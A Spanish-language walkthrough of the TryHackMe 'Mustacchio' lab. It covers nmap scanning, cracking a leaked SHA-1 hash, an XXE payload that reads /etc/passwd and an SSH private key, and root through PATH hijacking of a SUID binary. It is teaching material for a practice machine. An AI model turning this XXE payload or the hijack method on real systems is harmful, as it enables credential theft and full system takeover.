<div align="center">
    <img src="./assets/mustacchio_icon.png" width="400" height="400">
</div>

<div align="center">

# Mustacchio <!-- omit in toc -->
<!-- Fácil-#228B06 | Media-#BFA907 | Difícil-#A62100 -->
![TryHackMe](https://img.shields.io/badge/Plataforma-TryHackMe-A20606)
![Fácil](https://img.shields.io/badge/Dificultad-Fácil-228B06)

</div>

<br>

<div align="center">

| | |
|---|---|
| **Tags** | [**CWE-611: Improper Restriction of XML External Entity Reference**, **Path Hijacking**, **CWE-426: Untrusted Search Path**] |

</div>

## Índice  <!-- omit in toc -->

- [Escaneos](#escaneos)
- [Investigando servicio web](#investigando-servicio-web)
- [Shell con drac](#shell-con-drac)
- [Shell con root - escalada de privilegios](#shell-con-root---escalada-de-privilegios)


### Escaneos

```shell
nmap -p- --open -sS --min-rate 5000 -Pn -n 10.112.191.105 -oG target.log
```

```log
# Nmap 7.95 scan initiated Mon Nov 23 13:59:17 2026 as: nmap -p- --open -sS --min-rate 5000 -Pn -n -oG target.log 10.112.191.105
Host: 10.112.191.105 ()	Status: Up
Host: 10.112.191.105 ()	Ports: 22/open/tcp//ssh///, 80/open/tcp//http///, 8765/open/tcp//ultraseek-http///	Ignored State: filtered (65532)
# Nmap done at Mon Nov 23 13:59:44 2026 -- 1 IP address (1 host up) scanned in 26.83 seconds
```

```shell
nmap -p22,80,8765 -sV -sC 10.112.191.105 -oN openPorts.log
```

```log
# Nmap 7.95 scan initiated Mon Nov 23 14:00:17 2026 as: nmap -p22,80,8765 -sV -sC -oN openPorts.log 10.112.191.105
Nmap scan report for mustacchio.thm (10.112.191.105)
Host is up (0.098s latency).

PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 7.2p2 Ubuntu 4ubuntu2.10 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   2048 58:1b:0c:0f:fa:cf:05:be:4c:c0:7a:f1:f1:88:61:1c (RSA)
|   256 3c:fc:e8:a3:7e:03:9a:30:2c:77:e0:0a:1c:e4:52:e6 (ECDSA)
|_  256 9d:59:c6:c7:79:c5:54:c4:1d:aa:e4:d1:84:71:01:92 (ED25519)
80/tcp   open  http    Apache httpd 2.4.18 ((Ubuntu))
|_http-server-header: Apache/2.4.18 (Ubuntu)
|_http-title: Mustacchio | Home
| http-robots.txt: 1 disallowed entry 
|_/
8765/tcp open  http    nginx 1.10.3 (Ubuntu)
|_http-server-header: nginx/1.10.3 (Ubuntu)
|_http-title: Mustacchio | Login
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
# Nmap done at Mon Nov 23 14:00:34 2026 -- 1 IP address (1 host up) scanned in 17.10 second
```

<br>

### Investigando servicio web

Tenemos dos servicios web corriendo: uno por el puerto 80 y otro en el puerto `8765`. Si nos fijamos en el código fuente  de la página de inicio en el puerto `80` encontraremos algunas rutas y archivos estáticos, pero en la etiqueta `<head>` del documento hay una ruta bastante curiosa llamada `/custom/` la cual contiene a su vez la ruta `/js/` y un archivo `users.bak` dentro, si lo descargamos y abrimos con `sqlite3` y luego volcamos la base de datos podremos ver su contenido. Nos dará una contraseña encriptada en **SHA-1**, usamos `john` para desencriptar y encontraremos la contraseña.

<div align="center">
    <img src="./assets/homepage.png">
    <br>
    <em>Página de inicio puerto <code>80</code></em>
    <br><br>
    <img src="./assets/homepage-sc.png">
    <br>
    <em>Código fuente puerto <code>80</code></em>
    <br><br>
    <img src="./assets/users_bak.png">
    <br>
    <em><code>/custom/js/users.bak</code></em>
    <br><br>
    <img src="./assets/admin_creds.png">
    <br>
    <em>Credenciales de <strong>admin</strong></em>
</div>

<br><br>

Ahora con esta contraseña podemos ingresar por el puerto 8765 - HTTP con esas credenciales, una vez que estamos dentro como **admin** si vemos el código fuente encontraremos dos cosas interesantes: 1. El script que está en el documento HTML, hará saltar un `alert` si no introducimos XML en el campo de entrada es decir que tendremos que insertar XML para la explotación. 2. Hay un mensaje que dice que ahora "Barry puede ingresar usando su llave por el servicio SSH", así que ya tenemos un indicio de un usuario **Barry**.

<div align="center">
    <img src="./assets/login_page.png">
    <br>
    <em>Página de inicio de sesión - Puerto <code>8765</code></em>
    <br><br>
    <img src="./assets/logged_sc.png">
    <br>
    <em>Código fuente - Puerto <code>8765</code></em>
</div>

<br><br>

### Shell con drac

Luego de múltiples intentos encontramos el payload correcto, pueden buscar ayuda en [PayloadAllTheThings - XXE External Entity](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/XXE%20Injection#exploiting-xxe-to-perform-ssrf-attacks). Como el comentario nos dice que podemos usar la llave de SSH, apunto directo al usuario **barry** y su directorio correspondiente donde se almacenan las llaves. Encontraremos la llave PEM, que posteriormente podremos convertir a texto y crackear con `john`, entramos y conseguimos el primer flag 'user.txt'

> [!NOTE]
> 1. El siguiente es una Prueba de Concepto (PoC)
> 2. La llave llega en formato PEM RSA, podemos convertirla con `ssh2john`
> 3. En la ruta `/auth/dontforget.bak` podrán encontrar un modelo de XML para usar como payload


```xml
<!--?xml version="1.0" ?-->
<!DOCTYPE replace [<!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
 <userInfo>
  <name>John</name>
  <author>&xxe;</author>
  <comment>asd</comment>
 </userInfo>
```

<div align="center">
    <img src="./assets/poc_xxe.png">
    <br>
    <em>Payload - PoC - <code>/etc/passwd</code></em>
    <br><br>
    <img src="./assets/rsa_barry.png">
    <br>
    <em>Llave <strong>PEM RSA</strong> en <code>/home/barry/.ssh/id_rsa</code></em>
    <br><br>
    <img src="./assets/rsa_crack.png">
    <br>
    <em>Passphrase de la llave <strong>PEM RSA</strong></em>
    <br><br>
    <img src="./assets/ssh_first_flag.png">
    <br>
    <em>Ingresando por <strong>SSH</strong> y flag 'user.txt'</em>
</div>

<br><br>

Tras buscar un poco por el sistema, encontraremos en el directorio del usuario `joe` un binario llamado `live_log`, lo podremos traer para analizar a través de `scp`. Examinamos el binario con `ghidra` y encontramos que la función `main()` está asignando **UID** y **GID** a **0** (**root**) y lo más importante es que está llamando a `tail` sin su ruta absoluta, lo que abre el camino para un **Path Hijacking**. 

<div align="center">
    <img src="./assets/scp_bin.png">
    <br>
    <em>Descargando binario <code>live_log</code></em>
    <br><br>
    <img src="./assets/bin_ghidra.png">
    <br>
    <em>Análisis con <code>ghidra</code></em>
</div>

<br><br>

### Shell con root - escalada de privilegios

Nos dirigmos a `/tmp` y creamos un archivo llamado **tail**, escribimos algún código bash a nuestra conveniencia, en este caso copio el binario `/bin/bash` al directorio actual, añadimos el directorio actual a la variable `$PATH` y ejecutamos el binario `/home/joe/live_log`, copiará el binario de `bash` al directorio donde nos encontramos y lo tenemos que usar con el parámetro `-p` para que conserve el **SUID** y seremos **root**.

<div align="center">
    <img src="./assets/script_hj.png">
    <br>
    <em>Descargando binario <code>live_log</code></em>
    <br><br>
    <img src="./assets/pe_root_flag.png">
    <br>
    <em>Análisis con <code>ghidra</code></em>
</div>

<br><br>

---

<div align="center">

**HellHound DevSecOps**<br>
*Ciberseguridad, Análisis de Sistemas & Reports*

[![GitHub](https://img.shields.io/badge/GitHub-181717?style=flat&logo=github&logoColor=white)](https://github.com/xhellhoundx/)
[![YouTube](https://img.shields.io/badge/YouTube-FF0000?style=flat&logo=youtube&logoColor=white)](https://www.youtube.com/@H3llH0undDSO)
[![X](https://img.shields.io/badge/X-000000?style=flat&logo=x&logoColor=white)](https://x.com/hellhoundso)

</div>